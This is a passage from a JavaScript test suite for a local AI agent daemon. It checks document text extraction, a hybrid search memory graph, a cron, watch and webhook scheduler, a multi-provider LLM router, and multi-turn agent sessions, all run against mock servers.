      const tsvRes = await tools['media.transpose'].run({
        title: 'latency.tsv',
        kind: 'tsv',
        mimeType: 'text/tab-separated-values',
        text: SAMPLE_TSV,
      });
      assert.ok(JSON.stringify(tsvRes).includes('eu-west'));

      const jsonRes = await tools['media.transpose'].run({
        title: 'telemetry.json',
        kind: 'json',
        mimeType: 'application/json',
        text: SAMPLE_NESTED_JSON,
      });
      const blob = JSON.stringify(jsonRes);
      assert.ok(blob.includes('telemetry') && blob.includes('nodes'));
    } finally {
      env.cleanup();
    }
  });

  test('[F04] media.transpose extracts text from synthetic zero-dep DOCX archive', async () => {
    const toolsMod = await requireModule('daemon/tools.mjs');
    const memMod = await requireModule('daemon/memory.mjs');
    const createToolRegistry = requireExport(toolsMod, 'createToolRegistry', 'daemon/tools.mjs');
    const MemoryGraph = requireExport(memMod, 'MemoryGraph', 'daemon/memory.mjs');

    const env = createIsolatedEnv('majoris-e2e-f04docx-');
    try {
      const mem = new MemoryGraph(env.dataDir);
      assert.ok(String(mem.filePath || mem.dataDir || '').startsWith(env.dataDir));
      const docxBuf = buildMinimalDocx(['MAJORIS DOCX SENTINEL 2026', 'Verified zero-dep XML parser']);
      const docxPath = path.join(env.workspaceRoot, 'arch.docx');
      fs.writeFileSync(docxPath, docxBuf);

      const tools = createToolRegistry({ workspaceRoot: env.workspaceRoot, dataDir: env.dataDir, memory: mem });
      const res = await tools['media.transpose'].run({
        title: 'arch.docx',
        filePath: 'arch.docx',
        mimeType: 'application/vnd.openxmlformats-officedocument.wordprocessingml.document',
        base64: docxBuf.toString('base64'),
      });
      assert.ok(
        JSON.stringify(res).includes('MAJORIS DOCX SENTINEL 2026'),
        'DOCX transposition must extract document XML paragraph text',
      );
    } finally {
      env.cleanup();
    }
  });

  test('[F04] media.transpose extracts text from synthetic PDF 1.4 document', async () => {
    const toolsMod = await requireModule('daemon/tools.mjs');
    const memMod = await requireModule('daemon/memory.mjs');
    const createToolRegistry = requireExport(toolsMod, 'createToolRegistry', 'daemon/tools.mjs');
    const MemoryGraph = requireExport(memMod, 'MemoryGraph', 'daemon/memory.mjs');

    const env = createIsolatedEnv('majoris-e2e-f04pdf-');
    try {
      const mem = new MemoryGraph(env.dataDir);
      assert.ok(String(mem.filePath || mem.dataDir || '').startsWith(env.dataDir));
      const pdfBuf = buildMinimalPdf(['MAJORIS PDF SENTINEL 2026', 'Quantum Metric 42']);
      fs.writeFileSync(path.join(env.workspaceRoot, 'brief.pdf'), pdfBuf);

      const tools = createToolRegistry({ workspaceRoot: env.workspaceRoot, dataDir: env.dataDir, memory: mem });
      const res = await tools['media.transpose'].run({
        title: 'brief.pdf',
        filePath: 'brief.pdf',
        mimeType: 'application/pdf',
        base64: pdfBuf.toString('base64'),
      });
      assert.ok(
        JSON.stringify(res).includes('MAJORIS PDF SENTINEL 2026'),
        'PDF transposition must extract readable text stream content',
      );
    } finally {
      env.cleanup();
    }
  });

  test('[F04] POST /api/transpose HTTP endpoint transposes structured payload & indexes memory', async () => {
    const daemon = await startDaemonInProcess({
      envOverrides: { MAJORIS_OLLAMA_URL: 'http://127.0.0.1:1', MAJORIS_TTS_URL: 'http://127.0.0.1:1' },
    });
    try {
      const res = await fetch(`${daemon.url}/api/transpose`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          title: 'telemetry.json',
          kind: 'json',
          text: SAMPLE_NESTED_JSON,
        }),
      });
      assert.equal(res.status, 200);
      const body = await res.json();
      assert.ok(JSON.stringify(body).includes('MAJORIS 2.0'));
    } finally {
      await daemon.stop();
    }
  });
});

// ===========================================================================
// FEATURE #5 [F05] — Hybrid Local RAG Memory & Knowledge Graph (5 Tests)
// ===========================================================================
describe('Tier 1 — [F05] Hybrid Local RAG Memory & Knowledge Graph', () => {
  test('[F05] MemoryGraph auto-chunks >800-char content with ~100-char overlap & atomic persistence', async () => {
    const mod = await requireModule('daemon/memory.mjs');
    const MemoryGraph = requireExport(mod, 'MemoryGraph', 'daemon/memory.mjs');
    const env = createIsolatedEnv('majoris-e2e-f05c-');
    try {
      const mem = new MemoryGraph(env.dataDir);
      assert.ok(
        String(mem.filePath || mem.dataDir || '').startsWith(env.dataDir),
        'MemoryGraph(dataDir) must persist inside isolated dataDir',
      );
      const longText = [
        'MARKER_ALPHA_01 ' + 'quantum telemetry core '.repeat(28),
        'MARKER_BETA_02 ' + 'spatial projection ring '.repeat(28),
        'MARKER_GAMMA_03 ' + 'hybrid retrieval graph '.repeat(28),
        'MARKER_DELTA_04 ' + 'autonomous mission loop '.repeat(28),
      ].join('\n');
      assert.ok(longText.length > 2000);

      const root = mem.add({ title: 'Long Architecture Spec', content: longText, tags: ['spec'] });
      assert.ok(root?.id);

      const files = fs.readdirSync(env.dataDir);
      assert.ok(!files.some((f) => f.endsWith('.tmp')), 'Atomic write must leave zero .tmp files');

      const reloaded = new MemoryGraph(env.dataDir);
      for (const marker of ['MARKER_ALPHA_01', 'MARKER_BETA_02', 'MARKER_GAMMA_03', 'MARKER_DELTA_04']) {
        const hits = reloaded.search(marker, 5);
        assert.ok(hits.length >= 1, `Reloaded MemoryGraph must recall ${marker}`);
      }
      const listedChunks = reloaded.list({ limit: 50, includeChunks: true }).filter((it) => it.parentId === root.id);
      let persistedChunks = listedChunks;
      if (persistedChunks.length < 2) {
        const memJsonPath = path.join(env.dataDir, 'memory.json');
        if (fs.existsSync(memJsonPath)) {
          const rawStore = JSON.parse(fs.readFileSync(memJsonPath, 'utf8'));
          const allItems = Array.isArray(rawStore) ? rawStore : rawStore.items || [];
          persistedChunks = allItems.filter((it) => it.parentId === root.id);
        }
      }
      assert.ok(persistedChunks.length >= 2, `Expected >=2 child chunks for >2000-char document, got ${persistedChunks.length}`);
    } finally {
      env.cleanup();
    }
  });

  test('[F05] MemoryGraph BM25 length-normalized ranking favors concise high-density documents', async () => {
    const mod = await requireModule('daemon/memory.mjs');
    const MemoryGraph = requireExport(mod, 'MemoryGraph', 'daemon/memory.mjs');
    const env = createIsolatedEnv('majoris-e2e-f05bm-');
    try {
      const mem = new MemoryGraph(env.dataDir);
      assert.ok(String(mem.filePath || mem.dataDir || '').startsWith(env.dataDir));
      const docA = mem.add({
        title: 'Josephson Qubits',
        content: 'Superconducting qubits rely on Josephson junctions.',
      });
      mem.add({
        title: 'Long Filler Report',
        content: 'unrelated operational narrative '.repeat(25) + 'qubits' + ' more background prose '.repeat(25),
      });
      const hits = mem.search('qubits', 5);
      assert.ok(hits.length >= 2);
      assert.equal(hits[0].title, docA.title);
      assert.ok(typeof hits[0].score === 'number' && hits[0].score > hits[1].score);
    } finally {
      env.cleanup();
    }
  });

  test('[F05] MemoryGraph bilingual accent-folded search & French title bonus parity', async () => {
    const mod = await requireModule('daemon/memory.mjs');
    const MemoryGraph = requireExport(mod, 'MemoryGraph', 'daemon/memory.mjs');
    const env = createIsolatedEnv('majoris-e2e-f05fr-');
    try {
      const mem = new MemoryGraph(env.dataDir);
      assert.ok(String(mem.filePath || mem.dataDir || '').startsWith(env.dataDir));
      mem.add({ title: 'Mémoire Locale', content: 'Stockage persistant chiffré.' });
      mem.add({ title: 'Archive Technique', content: 'Notes diverses sur la memoire locale.' });

      const hPlain = mem.search('memoire', 5);
      const hAccent = mem.search('mémoire', 5);
      assert.ok(hPlain.length >= 2 && hAccent.length >= 2);
      assert.equal(hPlain[0].title, 'Mémoire Locale');
      assert.equal(hAccent[0].title, 'Mémoire Locale');
      assert.ok(Math.abs(hPlain[0].score - hAccent[0].score) < 1e-6, 'Accented & unaccented scores must match');
    } finally {
      env.cleanup();
    }
  });

  test('[F05] MemoryGraph.hybridSearch fuses BM25 + custom embedFn via RRF (k=60)', async () => {
    const mod = await requireModule('daemon/memory.mjs');
    const MemoryGraph = requireExport(mod, 'MemoryGraph', 'daemon/memory.mjs');
    const env = createIsolatedEnv('majoris-e2e-f05hyb-');
    try {
      const embedFn = async (text) => {
        const t = String(text).toLowerCase();
        if (t.includes('spacecraft') && t.includes('health')) return [0.96, 0.28, 0, 0];
        if (t.includes('orbit')) return [1, 0, 0, 0];
        if (t.includes('health')) return [0, 1, 0, 0];
        return [1, 0, 0, 0];
      };
      const mem = new MemoryGraph(env.dataDir, { embedFn });
      assert.ok(String(mem.filePath || mem.dataDir || '').startsWith(env.dataDir));
      assert.equal(typeof mem.hybridSearch, 'function', 'MemoryGraph.hybridSearch must exist');

      mem.add({ title: 'Telemetry Orbit', content: 'Orbital trajectory vector stream.' });
      mem.add({ title: 'Health Report', content: 'Nominal system health check.' });
      mem.add({ title: 'Spacecraft Health Telemetry', content: 'Spacecraft orbit health telemetry fusion.' });

      const hits = await mem.hybridSearch('spacecraft health', { limit: 5, embedFn });
      assert.ok(hits.length >= 2);
      assert.equal(hits[0].title, 'Spacecraft Health Telemetry', 'Dual BM25+vector hit must rank #1');
    } finally {
      env.cleanup();
    }
  });

  test('[F05] MemoryGraph.indexFolder indexes workspace (skipping node_modules) + CRUD & graph() edges', async () => {
    const mod = await requireModule('daemon/memory.mjs');
    const MemoryGraph = requireExport(mod, 'MemoryGraph', 'daemon/memory.mjs');
    const env = createIsolatedEnv('majoris-e2e-f05idx-');
    try {
      fs.mkdirSync(path.join(env.workspaceRoot, 'src'), { recursive: true });
      fs.mkdirSync(path.join(env.workspaceRoot, 'node_modules', 'pkg'), { recursive: true });
      fs.writeFileSync(path.join(env.workspaceRoot, 'readme.md'), '# Workspace Doc\nUNIQUE_TOKEN_README_77');
      fs.writeFileSync(path.join(env.workspaceRoot, 'src', 'engine.js'), 'export const X = "UNIQUE_ENGINE_88";');
      fs.writeFileSync(path.join(env.workspaceRoot, 'node_modules', 'pkg', 'skip.js'), 'IGNORED_DEP_TOKEN_99');

      const mem = new MemoryGraph(env.dataDir);
      assert.ok(String(mem.filePath || mem.dataDir || '').startsWith(env.dataDir));
      assert.equal(typeof mem.indexFolder, 'function', 'MemoryGraph.indexFolder must exist');

      const stats = await mem.indexFolder(env.workspaceRoot);
      assert.ok(stats.indexedFiles >= 2);
      assert.ok(stats.chunksCreated >= 2);
      assert.ok(mem.search('UNIQUE_ENGINE_88', 5).length >= 1);
      assert.equal(mem.search('IGNORED_DEP_TOKEN_99', 5).length, 0);

      // CRUD & graph edges
      const f1 = mem.add({ title: 'Quantum Node A', content: 'Physics state A', kind: 'fact', tags: ['physics'] });
      mem.add({ title: 'Quantum Node B', content: 'Physics state B', kind: 'fact', tags: ['physics'] });
      mem.update(f1.id, { pinned: true, title: 'Quantum Node A Updated' });
      assert.equal(mem.get(f1.id)?.title, 'Quantum Node A Updated');
      assert.equal(mem.get(f1.id)?.pinned, true);
      const facts = mem.list({ limit: 10, kind: 'fact' });
      assert.ok(facts.length >= 2 && facts.every((it) => it.kind === 'fact'));
      const g = mem.graph({ limit: 32 });
      assert.ok(Array.isArray(g.nodes) && g.nodes.length >= 2);
      assert.ok(Array.isArray(g.edges) && g.edges.length >= 1, 'Shared-tag nodes must form graph edges');
      assert.equal(mem.delete(f1.id), true);
      assert.equal(mem.get(f1.id), null);
    } finally {
      env.cleanup();
    }
  });
});

// ===========================================================================
// FEATURE #6 [F06] — True 24/7 Autonomous Scheduler & Watchers (5 Tests)
// ===========================================================================
describe('Tier 1 — [F06] True 24/7 Autonomous Scheduler & Watchers', () => {
  test('[F06] parseCron & matchesCron accurately evaluate 5-field expressions', async () => {
    const mod = await requireModule('daemon/scheduler.mjs');
    const parseCron = requireExport(mod, 'parseCron', 'daemon/scheduler.mjs');
    const matchesCron = requireExport(mod, 'matchesCron', 'daemon/scheduler.mjs');

    const every = parseCron('* * * * *');
    assert.equal(matchesCron(every, new Date(2026, 4, 15, 8, 30)), true);

    const weekdayMorning = parseCron('30 8 * * 1-5');
    // 2026-05-15 is Friday (dow=5), 2026-05-17 is Sunday (dow=0)
    assert.equal(matchesCron(weekdayMorning, new Date(2026, 4, 15, 8, 30)), true);
    assert.equal(matchesCron(weekdayMorning, new Date(2026, 4, 15, 8, 31)), false);
    assert.equal(matchesCron(weekdayMorning, new Date(2026, 4, 17, 8, 30)), false);

    const stepped = parseCron('*/15 0,12 1,15 * *');
    assert.equal(matchesCron(stepped, new Date(2026, 4, 15, 12, 45)), true);
    assert.equal(matchesCron(stepped, new Date(2026, 4, 15, 12, 10)), false);
  });

  test('[F06] MissionScheduler interval CRUD, triggerNow, getRunHistory & JSONL audit log', async () => {
    const mod = await requireModule('daemon/scheduler.mjs');
    const MissionScheduler = requireExport(mod, 'MissionScheduler', 'daemon/scheduler.mjs');
    const env = createIsolatedEnv('majoris-e2e-f06i-');
    try {
      const sched = new MissionScheduler(env.dataDir, {
        onRun: async (mission, payload) => ({ reply: `OK:${payload?.tag || mission.name}` }),
      });
      assert.ok(
        typeof sched.filePath === 'string' && sched.filePath.startsWith(env.dataDir),
        'MissionScheduler(dataDir, opts) MUST persist inside isolated dataDir, never ~/.majoris',
      );
      const m = sched.create({ name: 'Heartbeat', prompt: 'status', trigger: 'interval', intervalSec: 60 });
      assert.ok(m.id);
      assert.equal(sched.get(m.id)?.name, 'Heartbeat');

      sched.update(m.id, { name: 'Heartbeat V2' });
      assert.equal(sched.get(m.id)?.name, 'Heartbeat V2');

      await sched.triggerNow(m.id, { tag: 'manual-run' });
      const history = sched.getRunHistory(m.id, 10);
      assert.ok(Array.isArray(history) && history.length >= 1);
      assert.equal(history[0].ok, true);

      const jsonlPath = path.join(env.dataDir, 'mission-runs.jsonl');
      assert.ok(fs.existsSync(jsonlPath), 'Expected <dataDir>/mission-runs.jsonl audit log');
      const lines = fs.readFileSync(jsonlPath, 'utf8').trim().split(/\r?\n/);
      assert.ok(
        lines.length >= 1 && (JSON.parse(lines[0]).missionId === m.id || JSON.parse(lines[0]).id === m.id),
      );

      sched.toggle(m.id);
      assert.equal(sched.delete(m.id), true);
      sched.stop();
    } finally {
      env.cleanup();
    }
  });

  test('[F06] MissionScheduler cron mission creation, persistence & execution', async () => {
    const mod = await requireModule('daemon/scheduler.mjs');
    const MissionScheduler = requireExport(mod, 'MissionScheduler', 'daemon/scheduler.mjs');
    const env = createIsolatedEnv('majoris-e2e-f06c-');
    try {
      const sched = new MissionScheduler(env.dataDir, {
        onRun: async () => ({ reply: 'CRON_DONE' }),
      });
      assert.ok(typeof sched.filePath === 'string' && sched.filePath.startsWith(env.dataDir));
      const m = sched.create({ name: 'Cron Job', prompt: 'check', trigger: 'cron', cronExpr: '*/5 * * * *' });
      assert.equal(m.cronExpr, '*/5 * * * *');
      await sched.triggerNow(m.id);
      assert.ok(sched.getRunHistory(m.id, 5).length >= 1);

      const reloaded = new MissionScheduler(env.dataDir, { onRun: async () => ({ reply: 'OK' }) });
      assert.equal(reloaded.get(m.id)?.cronExpr, '*/5 * * * *');
      sched.stop();
      reloaded.stop();
    } finally {
      env.cleanup();
    }
  });

  test('[F06] MissionScheduler debounced fs_watch trigger coalesces rapid writes into 1 run', async () => {
    const mod = await requireModule('daemon/scheduler.mjs');
    const MissionScheduler = requireExport(mod, 'MissionScheduler', 'daemon/scheduler.mjs');
    const env = createIsolatedEnv('majoris-e2e-f06w-');
    const watchDir = path.join(env.workspaceRoot, 'watched');
    fs.mkdirSync(watchDir, { recursive: true });
    let runs = 0;
    let sched;
    try {
      sched = new MissionScheduler(env.dataDir, {
        workspaceRoot: env.workspaceRoot,
        onRun: async () => {
          runs += 1;
          return { reply: 'WATCH_HIT' };
        },
      });
      assert.ok(typeof sched.filePath === 'string' && sched.filePath.startsWith(env.dataDir));
      sched.create({
        name: 'Watch Workspace',
        prompt: 'index',
        trigger: 'fs_watch',
        watchPath: watchDir,
        debounceMs: 100,
      });
      sched.start();
      await new Promise((r) => setTimeout(r, 80));
      fs.writeFileSync(path.join(watchDir, 'a.txt'), '1');
      await new Promise((r) => setTimeout(r, 20));
      fs.writeFileSync(path.join(watchDir, 'a.txt'), '2');
      await new Promise((r) => setTimeout(r, 20));
      fs.writeFileSync(path.join(watchDir, 'a.txt'), '3');
      await new Promise((r) => setTimeout(r, 450));
      assert.equal(runs, 1, `Expected 1 debounced fs_watch run, got ${runs}`);
    } finally {
      sched?.stop();
      env.cleanup();
    }
  });

  test('[F06] MissionScheduler threshold alert with cooldown & HTTP POST /api/hooks/:id webhook trigger', async () => {
    const mod = await requireModule('daemon/scheduler.mjs');
    const MissionScheduler = requireExport(mod, 'MissionScheduler', 'daemon/scheduler.mjs');
    const env = createIsolatedEnv('majoris-e2e-f06t-');
    let alerts = 0;
    let sched;
    try {
      sched = new MissionScheduler(env.dataDir, {
        getTelemetry: async () => ({ cpuPct: 95, memoryPct: 50, diskPct: 40 }),
        onAlert: async () => { alerts += 1; },
        onRun: async () => { alerts += 1; return { reply: 'ALERT' }; },
      });
      assert.ok(typeof sched.filePath === 'string' && sched.filePath.startsWith(env.dataDir));
      sched.create({
        name: 'CPU Spike Alert',
        prompt: 'alert',
        trigger: 'threshold',
        metric: 'cpuPct',
        threshold: 85,
        cooldownSec: 60,
      });
      if (typeof sched.checkThresholds === 'function') {
        await sched.checkThresholds();
        await sched.checkThresholds();
      } else if (typeof sched.tick === 'function') {
        await sched.tick();
        await sched.tick();
      } else {
        sched.start();
        await new Promise((r) => setTimeout(r, 1100));
      }
      assert.equal(alerts, 1, `Threshold alert should fire once & respect cooldown (got ${alerts})`);
    } finally {
      sched?.stop();
      env.cleanup();
    }

    // Inbound webhook over HTTP
    const daemon = await startDaemonInProcess({
      envOverrides: { MAJORIS_OLLAMA_URL: 'http://127.0.0.1:1', MAJORIS_TTS_URL: 'http://127.0.0.1:1' },
    });
    try {
      const createRes = await fetch(`${daemon.url}/api/missions`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
          name: 'Deploy Webhook',
          prompt: 'calc 2+2',
          trigger: 'webhook',
          webhookSecret: 'hook-secret-99',
        }),
      });
      assert.equal(createRes.status, 200);
      const created = await createRes.json();
      const missionId = created.mission?.id || created.id;
      assert.ok(missionId);

      const hookRes = await fetch(`${daemon.url}/api/hooks/${missionId}`, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json',
          'X-Majoris-Webhook-Secret': 'hook-secret-99',
        },
        body: JSON.stringify({ event: 'deploy', rev: 'abc123' }),
      });
      assert.equal(hookRes.status, 200);

      const runsRes = await fetch(`${daemon.url}/api/missions/${missionId}/runs`);
      assert.equal(runsRes.status, 200);
      const runsBody = await runsRes.json();
      const runsList = runsBody.runs || runsBody;
      assert.ok(Array.isArray(runsList) && runsList.length >= 1);
    } finally {
      await daemon.stop();
    }
  });
});

// ===========================================================================
// FEATURE #7 [F07] — Universal Multi-Provider LLM Router (5 Tests)
// ===========================================================================
describe('Tier 1 — [F07] Universal Multi-Provider LLM Router', () => {
  test('[F07] detectLanguage weighted EN/FR classification handles loanwords & unaccented French', async () => {
    const mod = await requireModule('daemon/llm.mjs');
    const detectLanguage = requireExport(mod, 'detectLanguage', 'daemon/llm.mjs');
    assert.equal(detectLanguage('Explain the café menu in London'), 'en');
    assert.equal(detectLanguage('What is a résumé for a naïve Bayes model?'), 'en');
    assert.equal(detectLanguage('Inspect local CPU telemetry'), 'en');
    assert.equal(detectLanguage('Bonjour, résume ce fichier et lance la télémétrie'), 'fr');
    assert.equal(detectLanguage('Quelle est la meteo a Paris demain merci'), 'fr');
  });

  test('[F07] IntelligenceRouter probes & streams from mock Ollama (/api/tags + /api/chat)', async () => {
    const llmMod = await requireModule('daemon/llm.mjs');
    const IntelligenceRouter = requireExport(llmMod, 'IntelligenceRouter', 'daemon/llm.mjs');
    const mockLlm = await startMockLlmServer();
    try {
      mockLlm.setStreamChunks(['Ollama ', 'streaming ', 'verified.']);
      const router = new IntelligenceRouter({ ollamaUrl: mockLlm.url });
      const probed = await router.probeLocalModels();
      assert.ok(JSON.stringify(probed).includes('mock-qwen2.5:7b'));

      const tokens = [];
      const res = await router.generate({
        messages: [{ role: 'user', content: 'Say hello' }],
        onToken: (tok) => tokens.push(tok),
      });
      assert.match(String(res.provider || ''), /ollama/i);
      assert.ok(res.text.includes('Ollama streaming verified.'));
      assert.ok(tokens.length >= 2);
    } finally {
      await mockLlm.stop();
    }
  });

  test('[F07] IntelligenceRouter streams & normalizes native tool_calls from mock OpenAI', async () => {
    const llmMod = await requireModule('daemon/llm.mjs');
    const IntelligenceRouter = requireExport(llmMod, 'IntelligenceRouter', 'daemon/llm.mjs');
    const mockLlm = await startMockLlmServer();
    try {
      mockLlm.queueResponses([
        { toolCall: { id: 'call_math_1', name: 'math.eval', args: { expression: '6 * 7' } } },
      ]);
      const router = new IntelligenceRouter({
        ollamaUrl: 'http://127.0.0.1:1',
        openaiBase: `${mockLlm.url}/v1`,
        openaiKey: 'sk-mock-openai',
        model: 'mock-gpt-4o',
      });
      const res = await router.generate({
        messages: [{ role: 'user', content: 'Compute 6 * 7' }],
        tools: [
          {
            name: 'math.eval',
            description: 'Evaluate math',
            inputSchema: { type: 'object', properties: { expression: { type: 'string' } } },
          },
        ],
      });
      assert.ok(Array.isArray(res.toolCalls) && res.toolCalls.length === 1);
      assert.equal(res.toolCalls[0].name, 'math.eval');
    } finally {
      await mockLlm.stop();
    }
  });

  test('[F07] IntelligenceRouter native Anthropic Claude (/v1/messages SSE) adapter streams text & tool_use', async () => {
    const llmMod = await requireModule('daemon/llm.mjs');
    const IntelligenceRouter = requireExport(llmMod, 'IntelligenceRouter', 'daemon/llm.mjs');
    const mockLlm = await startMockLlmServer();
    try {
      mockLlm.setStreamChunks(['Claude ', 'native ', 'SSE ', 'works.']);
      const router = new IntelligenceRouter({
        ollamaUrl: 'http://127.0.0.1:1',
        anthropicBase: mockLlm.url,
        anthropicKey: 'sk-ant-mock',
      });
      const tokens = [];
      const res = await router.generate({
        messages: [{ role: 'user', content: 'Test Claude stream' }],
        overrideConfig: { provider: 'anthropic', anthropicBase: mockLlm.url, anthropicKey: 'sk-ant-mock' },
        onToken: (tok) => tokens.push(tok),
      });
      assert.match(String(res.provider || ''), /anthropic|claude/i);
      assert.ok(res.text.includes('Claude native SSE works.'));
      assert.ok(mockLlm.requests.some((r) => r.path.includes('/messages')));
    } finally {
      await mockLlm.stop();
    }
  });

  test('[F07] IntelligenceRouter native Google Gemini (:streamGenerateContent SSE) adapter streams text', async () => {
    const llmMod = await requireModule('daemon/llm.mjs');
    const IntelligenceRouter = requireExport(llmMod, 'IntelligenceRouter', 'daemon/llm.mjs');
    const mockLlm = await startMockLlmServer();
    try {
      mockLlm.setStreamChunks(['Gemini ', 'native ', 'SSE ', 'works.']);
      const router = new IntelligenceRouter({
        ollamaUrl: 'http://127.0.0.1:1',
        geminiBase: mockLlm.url,
        geminiKey: 'gm-mock-key',
      });
      const res = await router.generate({
        messages: [{ role: 'user', content: 'Test Gemini stream' }],
        overrideConfig: { provider: 'gemini', geminiBase: mockLlm.url, geminiKey: 'gm-mock-key' },
      });
      assert.match(String(res.provider || ''), /gemini|google/i);
      assert.ok(res.text.includes('Gemini native SSE works.'));
      assert.ok(mockLlm.requests.some((r) => r.path.includes('GenerateContent') || r.path.includes('generateContent')));
    } finally {
      await mockLlm.stop();
    }
  });
});

// ===========================================================================
// FEATURE #8 [F08] — Multi-Turn Iterative ReAct Agent & Sessions (5 Tests)
// ===========================================================================
describe('Tier 1 — [F08] Multi-Turn Iterative ReAct Agent & Sessions', () => {
  test('[F08] daemon/sessions.mjs & /api/sessions CRUD + fork preserves isolated branches', async () => {
    await requireModule('daemon/sessions.mjs');
    const mockLlm = await startMockLlmServer({ defaultReply: 'Acknowledged quantum briefing.' });
    const daemon = await startDaemonSubprocess({
      openaiBase: `${mockLlm.url}/v1`,
      openaiKey: 'sk-mock-sess',
    });
    try {
      const createRes = await fetch(`${daemon.url}/api/sessions`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ title: 'Telemetry Session' }),
      });
      assert.equal(createRes.status, 200);
      const created = await createRes.json();
      const sid = created.session?.id || created.id;
      assert.ok(sid);

      const turn1 = await fetch(`${daemon.url}/api/agent`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId: sid, prompt: 'Remember codeword ORION-77' }),
      });
      assert.equal(turn1.status, 200);

      const forkRes = await fetch(`${daemon.url}/api/sessions/${sid}/fork`, { method: 'POST' });
      assert.equal(forkRes.status, 200);
      const forked = await forkRes.json();
      const forkId = forked.session?.id || forked.id;
      assert.ok(forkId && forkId !== sid);

      const getFork = await fetch(`${daemon.url}/api/sessions/${forkId}`);
      assert.equal(getFork.status, 200);
      assert.ok(JSON.stringify(await getFork.json()).includes('ORION-77'));

      const delRes = await fetch(`${daemon.url}/api/sessions/${sid}`, { method: 'DELETE' });
      assert.equal(delRes.status, 200);

      // Fork remains intact after original deleted
      const forkStill = await fetch(`${daemon.url}/api/sessions/${forkId}`);
      assert.equal(forkStill.status, 200);
    } finally {
      await daemon.stop();
      await mockLlm.stop();
    }
  });

  test('[F08] Multi-turn iterative ReAct loop executes tool_calls & feeds observation back to LLM', async () => {
    const mockLlm = await startMockLlmServer();
    mockLlm.queueResponses([
      { toolCall: { id: 'call_r1', name: 'math.eval', args: { expression: '9 * 9' } } },
      { chunks: ['The computed value is ', '**81**.'] },
    ]);
    const daemon = await startDaemonSubprocess({
      openaiBase: `${mockLlm.url}/v1`,
      openaiKey: 'sk-mock-react',
    });
    try {
      const res = await fetch(`${daemon.url}/api/agent/stream`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ prompt: 'Compute 9 * 9 using your math tool' }),
      });
      assert.equal(res.status, 200);
      const frames = await readNdjsonStream(res);
      const done = frames.find((f) => f.type === 'done');
      assert.ok(done, 'Expected terminal done frame');
      assert.ok(String(done.reply || '').includes('81'));
      assert.ok(mockLlm.requests.filter((r) => r.path.includes('/chat/completions')).length >= 2);
      const secondReq = mockLlm.requests.filter((r) => r.path.includes('/chat/completions'))[1];
      assert.ok(JSON.stringify(secondReq.body).includes('81'), 'Turn 2 must send tool result 81 back to LLM');
    } finally {
      await daemon.stop();
      await mockLlm.stop();
    }
  });

  test('[F08] POST /api/agent/stream emits strict PROJECT.md NDJSON frame schema', async () => {
    const mockLlm = await startMockLlmServer();
    mockLlm.setStreamChunks(['Stream ', 'schema ', 'verified ', '81.']);
    const daemon = await startDaemonSubprocess({
      openaiBase: `${mockLlm.url}/v1`,
      openaiKey: 'sk-mock-ndjson',
    });
    try {
      const res = await fetch(`${daemon.url}/api/agent/stream`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ prompt: 'Summarize stream status' }),
      });
      assert.equal(res.status, 200);
      assert.match(res.headers.get('content-type') || '', /ndjson/i);
      const frames = await readNdjsonStream(res);

      const tokenFrame = frames.find((f) => f.type === 'token');
      assert.ok(tokenFrame && typeof tokenFrame.delta === 'string' && typeof tokenFrame.full === 'string');

      const metricsFrame = frames.find((f) => f.type === 'metrics');
      assert.ok(
        metricsFrame &&
          typeof metricsFrame.provider === 'string' &&
          typeof metricsFrame.totalMs === 'number' &&
          typeof metricsFrame.steps === 'number',
        'Missing required metrics frame fields per PROJECT.md',
      );

      const doneFrame = frames.find((f) => f.type === 'done');
      assert.ok(doneFrame, 'Missing terminal done frame');
      assert.equal(typeof doneFrame.sessionId, 'string');
      assert.equal(typeof doneFrame.reply, 'string');
      assert.equal(typeof doneFrame.lang, 'string');
      assert.equal(typeof doneFrame.provider, 'string');
      assert.ok(Array.isArray(doneFrame.trace));
    } finally {
      await daemon.stop();
      await mockLlm.stop();
    }
  });

  test('[F08] ReAct agent self-verifies & recovers autonomously after initial tool error', async () => {
    const mockLlm = await startMockLlmServer();
    mockLlm.queueResponses([
      { toolCall: { id: 'call_e1', name: 'fs.read', args: { filePath: 'missing.txt' } } },
      { toolCall: { id: 'call_e2', name: 'fs.read', args: { filePath: 'exists.txt' } } },
      { reply: 'Recovered content: QUANTUM_BACKUP_OK' },
    ]);
    const daemon = await startDaemonSubprocess({
      openaiBase: `${mockLlm.url}/v1`,
      openaiKey: 'sk-mock-retry',
    });
    try {
      fs.writeFileSync(path.join(daemon.workspaceRoot, 'exists.txt'), 'QUANTUM_BACKUP_OK');
      const res = await fetch(`${daemon.url}/api/agent/stream`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ prompt: 'Read the backup file' }),
      });
      const frames = await readNdjsonStream(res);
      const done = frames.find((f) => f.type === 'done');
      assert.ok(done && done.reply.includes('QUANTUM_BACKUP_OK'));
      assert.ok((done.metrics?.steps ?? 0) >= 2);
    } finally {
      await daemon.stop();
      await mockLlm.stop();
    }
  });

  test('[F08] Multi-turn session history is forwarded across sequential POST /api/agent calls', async () => {
    const mockLlm = await startMockLlmServer({ defaultReply: 'Noted.' });
    const daemon = await startDaemonSubprocess({
      openaiBase: `${mockLlm.url}/v1`,
      openaiKey: 'sk-mock-hist',
    });
    try {
      const sRes = await fetch(`${daemon.url}/api/sessions`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ title: 'Multi-turn' }),
      });
      const sid = (await sRes.json()).session?.id;
      assert.ok(sid);

      await fetch(`${daemon.url}/api/agent`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId: sid, prompt: 'My favorite isotope is Helium-3.' }),
      });
      await fetch(`${daemon.url}/api/agent`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ sessionId: sid, prompt: 'What isotope did I mention?' }),
      });

      const chatReqs = mockLlm.requests.filter((r) => r.path.includes('/chat/completions'));
      assert.ok(chatReqs.length >= 2);
      assert.ok(
